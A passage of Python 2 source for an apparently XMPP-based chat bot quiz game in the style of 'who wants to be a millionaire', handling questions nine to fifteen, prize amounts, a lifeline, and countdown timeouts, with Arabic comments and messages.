           sual9 = random.choice(Question9['m'].keys()) 
           hear9 = ''.join(Question9['m'][sual9].keys())  
           guab9 = ''.join(Question9['m'][sual9][hear9].keys()) 
           new9 = Question9['m'][sual9][hear9][guab9]	
           Game_Bot1[s[1]][jid]['9t']=new9		   
           Game_Bot1[s[1]][jid]['9']=guab9
           Game_Bot1[s[1]][jid]['9s']=sual9
           Game_Bot1[s[1]][jid]['9h']=hear9	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual9x = ''.join(Game_Bot1[s[1]][jid]['9s'])
           hear9x = ''.join(Game_Bot1[s[1]][jid]['9h'])		   
           msg(s[3],s[1], StArT_Game[8]%(sual9x,hear9x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty9(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==10 and Melody_Game['melody'][s[1]][jid]['c']==8:	
            del START1[s[1]]			
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال التاسع
         if Melody_Game['melody'][s[1]][jid]['a']==10 and Melody_Game['melody'][s[1]][jid]['c']==9: 
          guab9x = ''.join(Game_Bot1[s[1]][jid]['9'])
          hear9x = ''.join(Game_Bot1[s[1]][jid]['9h'])	
          agabat9 = ''.join(Game_Bot1[s[1]][jid]['9t'])				  
          if p == guab9x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[31])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[56])  	
           Game_Bot['rsed'][jid]="16000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto9(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]:
           msg(s[3],s[1],StArT_Game[21]% agabat9)		
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear9x: pass		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[55])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="1000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #10  متابعة السوال العاشر
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==11 and Melody_Game['melody'][s[1]][jid]['c']==9:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual10 = random.choice(Question10['m'].keys()) 
           hear10 = ''.join(Question10['m'][sual10].keys())  
           guab10 = ''.join(Question10['m'][sual10][hear10].keys())   
           new10 = Question10['m'][sual10][hear10][guab10]	
           Game_Bot1[s[1]][jid]['10t']=new10		   
           Game_Bot1[s[1]][jid]['10']=guab10
           Game_Bot1[s[1]][jid]['10s']=sual10
           Game_Bot1[s[1]][jid]['10h']=hear10	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual10x = ''.join(Game_Bot1[s[1]][jid]['10s'])
           hear10x = ''.join(Game_Bot1[s[1]][jid]['10h'])		   
           msg(s[3],s[1], StArT_Game[9]%(sual10x,hear10x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty10(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==11 and Melody_Game['melody'][s[1]][jid]['c']==9:	
            del START1[s[1]]			
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال العاشر
         if Melody_Game['melody'][s[1]][jid]['a']==11 and Melody_Game['melody'][s[1]][jid]['c']==10: 
          guab10x = ''.join(Game_Bot1[s[1]][jid]['10'])
          hear10x = ''.join(Game_Bot1[s[1]][jid]['10h']) 
          agabat10 = ''.join(Game_Bot1[s[1]][jid]['10t'])		  
          if p == guab10x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[32])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[58])  	
           Game_Bot['rsed'][jid]="32000"   
           Game_Bot['sapt'][jid]="32000" 		   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           stop_game_auto10(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]:
           msg(s[3],s[1],StArT_Game[21]% agabat10)		
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear10x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[57])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="1000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 	
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #11  متابعة السوال الحادي عشر
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==12 and Melody_Game['melody'][s[1]][jid]['c']==10:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual11 = random.choice(Question11['m'].keys()) 
           hear11 = ''.join(Question11['m'][sual11].keys())  
           guab11 = ''.join(Question11['m'][sual11][hear11].keys()) 
           new11 = Question11['m'][sual11][hear11][guab11]	
           Game_Bot1[s[1]][jid]['11t']=new11		   
           Game_Bot1[s[1]][jid]['11']=guab11
           Game_Bot1[s[1]][jid]['11s']=sual11
           Game_Bot1[s[1]][jid]['11h']=hear11	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual11x = ''.join(Game_Bot1[s[1]][jid]['11s'])
           hear11x = ''.join(Game_Bot1[s[1]][jid]['11h'])		   
           msg(s[3],s[1], StArT_Game[10]%(sual11x,hear11x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty11(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==12 and Melody_Game['melody'][s[1]][jid]['c']==10:	
            del START1[s[1]]			
            msg(s[3],s[1],StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الحادي عشر
         if Melody_Game['melody'][s[1]][jid]['a']==12 and Melody_Game['melody'][s[1]][jid]['c']==11: 
          guab11x = ''.join(Game_Bot1[s[1]][jid]['11'])
          hear11x = ''.join(Game_Bot1[s[1]][jid]['11h'])  	
          agabat11 = ''.join(Game_Bot1[s[1]][jid]['11t'])		  
          if p == guab11x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[33])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[60])  	
           Game_Bot['rsed'][jid]="64000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto11(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat11)		
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear11x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[59])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="32000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 			   
           del START1[s[1]] 	
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #12 متابعة السوال الثاني عشر
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==13 and Melody_Game['melody'][s[1]][jid]['c']==11:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual12 = random.choice(Question12['m'].keys()) 
           hear12 = ''.join(Question12['m'][sual12].keys())  
           guab12 = ''.join(Question12['m'][sual12][hear12].keys())  	
           new12 = Question12['m'][sual12][hear12][guab12]	
           Game_Bot1[s[1]][jid]['12t']=new12		   
           Game_Bot1[s[1]][jid]['12']=guab12
           Game_Bot1[s[1]][jid]['12s']=sual12
           Game_Bot1[s[1]][jid]['12h']=hear12	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual12x = ''.join(Game_Bot1[s[1]][jid]['12s'])
           hear12x = ''.join(Game_Bot1[s[1]][jid]['12h'])		   
           msg(s[3],s[1], StArT_Game[11]%(sual12x,hear12x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty12(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==13 and Melody_Game['melody'][s[1]][jid]['c']==11:	
            del START1[s[1]]		
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الثاني عشر
         if Melody_Game['melody'][s[1]][jid]['a']==13 and Melody_Game['melody'][s[1]][jid]['c']==12: 
          guab12x = ''.join(Game_Bot1[s[1]][jid]['12'])
          hear12x = ''.join(Game_Bot1[s[1]][jid]['12h'])
          agabat12 = ''.join(Game_Bot1[s[1]][jid]['12t']) 		  
          if p == guab12x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[34])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[62])  	
           Game_Bot['rsed'][jid]="125000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto12(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat12)		
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear12x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[61])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="32000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 	
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 			   
         #13  متابعة السوال الثالث عشر
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==14 and Melody_Game['melody'][s[1]][jid]['c']==12:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual13 = random.choice(Question13['m'].keys()) 
           hear13 = ''.join(Question13['m'][sual13].keys())  
           guab13 = ''.join(Question13['m'][sual13][hear13].keys()) 
           new13 = Question13['m'][sual13][hear13][guab13]	
           Game_Bot1[s[1]][jid]['13t']=new13			   
           Game_Bot1[s[1]][jid]['13']=guab13
           Game_Bot1[s[1]][jid]['13s']=sual13
           Game_Bot1[s[1]][jid]['13h']=hear13	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual13x = ''.join(Game_Bot1[s[1]][jid]['13s'])
           hear13x = ''.join(Game_Bot1[s[1]][jid]['13h'])		   
           msg(s[3],s[1], StArT_Game[12]%(sual13x,hear13x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty13(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==14 and Melody_Game['melody'][s[1]][jid]['c']==12:	
            del START1[s[1]]			
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الثالث عشر
         if Melody_Game['melody'][s[1]][jid]['a']==14 and Melody_Game['melody'][s[1]][jid]['c']==13: 
          guab13x = ''.join(Game_Bot1[s[1]][jid]['13'])
          hear13x = ''.join(Game_Bot1[s[1]][jid]['13h'])
          agabat13 = ''.join(Game_Bot1[s[1]][jid]['13t'])		  
          if p == guab13x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[35])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[64])  	
           Game_Bot['rsed'][jid]="250000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto13(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]:
           msg(s[3],s[1],StArT_Game[21]% agabat13)			   
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear13x: pass		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[63])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="32000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 			   
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #14 متابعة السوال الرابع عشر
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==15 and Melody_Game['melody'][s[1]][jid]['c']==13:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual14 = random.choice(Question14['m'].keys()) 
           hear14 = ''.join(Question14['m'][sual14].keys())  
           guab14 = ''.join(Question14['m'][sual14][hear14].keys())  	
           new14 = Question14['m'][sual14][hear14][guab14]	
           Game_Bot1[s[1]][jid]['14t']=new14		   
           Game_Bot1[s[1]][jid]['14']=guab14
           Game_Bot1[s[1]][jid]['14s']=sual14
           Game_Bot1[s[1]][jid]['14h']=hear14				   
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual14x = ''.join(Game_Bot1[s[1]][jid]['14s'])
           hear14x = ''.join(Game_Bot1[s[1]][jid]['14h'])		   
           msg(s[3],s[1], StArT_Game[13]%(sual14x,hear14x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty14(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==15 and Melody_Game['melody'][s[1]][jid]['c']==13:	
            del START1[s[1]]			
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الرابع عشر
         if Melody_Game['melody'][s[1]][jid]['a']==15 and Melody_Game['melody'][s[1]][jid]['c']==14: 
          guab14x = ''.join(Game_Bot1[s[1]][jid]['14'])
          hear14x = ''.join(Game_Bot1[s[1]][jid]['14h']) 
          agabat14 = ''.join(Game_Bot1[s[1]][jid]['14t']) 		  
          if p == guab14x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[36])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[66])  	
           Game_Bot['rsed'][jid]="500000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           stop_game_auto14(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]:
           msg(s[3],s[1],StArT_Game[21]% agabat14)	
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear14x: pass		 		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[65])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="32000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		
           del START1[s[1]] 	
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #14 متابعة السوال الخامس عشر
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==16 and Melody_Game['melody'][s[1]][jid]['c']==14:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual15 = random.choice(Question15['m'].keys()) 
           hear15 = ''.join(Question15['m'][sual15].keys())  
           guab15 = ''.join(Question15['m'][sual15][hear15].keys()) 
           new15 = Question15['m'][sual15][hear15][guab15]		   
           Game_Bot1[s[1]][jid]['15']=guab15
           Game_Bot1[s[1]][jid]['15s']=sual15
           Game_Bot1[s[1]][jid]['15h']=hear15
           Game_Bot1[s[1]][jid]['15t']=new15		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual15x = ''.join(Game_Bot1[s[1]][jid]['15s'])
           hear15x = ''.join(Game_Bot1[s[1]][jid]['15h'])		   
           msg(s[3],s[1], StArT_Game[14]%(sual15x,hear15x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty15(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==16 and Melody_Game['melody'][s[1]][jid]['c']==14:	
            del Game_Bot1[s[1]][jid]		   
            write_file(Game_Bot1_FILE, str(Game_Bot1))
            del Melody_Game['melody'][s[1]][jid]
            write_file(Melody_Game_FILE, str(Melody_Game))				
            msg(s[3],s[1], StArT_Game[18])    
			
         #سوال الخامس عشر
         if Melody_Game['melody'][s[1]][jid]['a']==16 and Melody_Game['melody'][s[1]][jid]['c']==15: 
          guab15x = ''.join(Game_Bot1[s[1]][jid]['15'])
          hear15x = ''.join(Game_Bot1[s[1]][jid]['15h'])	
          agabat15 = ''.join(Game_Bot1[s[1]][jid]['15t'])		  
          if p == guab15x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[37])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[38])  	
           Game_Bot['rsed'][jid]="1000000"   
           Game_Bot['sapt'][jid]="1000000"  		   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           del START1[s[1]]  
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))	   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]:
           msg(s[3],s[1],StArT_Game[21]% agabat15)		
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear15x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[67])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="32000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	 		   
		   
 else: return 


register_message_handler(handler_chat_message)	 




def natoxty(g,n,u,p):
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==2 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==2 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==2 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==2 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==2 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==2 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))		
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))  
   msg(g,n, Game_Time_out_R[0])  
   del START1[n]  
   msg(g,n, "تم اغلاق ملف اللعبة")   
 except: pass
 
def natoxty1(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==3 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==3 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==3 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==3 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==3 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==3 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	
   msg(g,n, Game_Time_out_R[1])	
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))   
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass
 
def natoxty2(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==4 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==4 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==4 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==4 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==4 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==4 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	
   msg(g,n, Game_Time_out_R[2])	
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty3(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==5 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==5 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==5 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==5 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==5 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==5 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[3])
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty5(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==6 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==6 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==6 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==6 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==6 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==6 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[4])
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty6(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==7 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==7 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==7 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==7 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==7 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==7 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[5])
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty7(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==8 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==8 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==8 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==8 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==8 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==8 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[6])
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty8(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==9 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==9 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==9 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==9 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==9 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==9 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[7])  
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))   
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty9(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==10 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==10 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==10 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==10 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==10 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)   
  if Melody_Game['melody'][n][u]['a']==10 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[8])  
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty10(g,n,u,p):	
 try:
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==11 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==11 and n in START1: 
   msg(g,n, "4")
